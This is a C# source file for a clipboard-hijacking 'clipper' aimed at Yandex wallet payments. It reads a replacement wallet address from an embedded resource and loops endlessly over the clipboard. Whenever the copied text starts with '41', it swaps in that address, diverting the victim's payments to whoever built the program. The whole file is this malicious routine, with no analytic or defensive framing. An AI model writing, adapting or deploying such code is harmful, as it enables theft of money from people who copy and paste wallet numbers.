using System;
using System.Reflection;
using System.Text;
using TextCopy;


namespace SmallClipper
{
    class YandexWallet
    {
        public void YandexClipper()
        {
            var asm = Assembly.GetExecutingAssembly();
            var s = asm.GetManifestResourceStream("Clipper.Sdata.yandex_wallet.txt");
            var r = new StreamReader(s, Encoding.UTF8);
            string ya_wa_ad = r.ReadToEnd();
            string yandex_wallet_address = ya_wa_ad;
            while (true)
            {
                string buffer = ClipboardService.GetText();
                if (!string.IsNullOrEmpty(buffer) && buffer.Substring(0, 2) == "41")
                {
                    ClipboardService.SetText(yandex_wallet_address);
                }
            }
        }
    }
}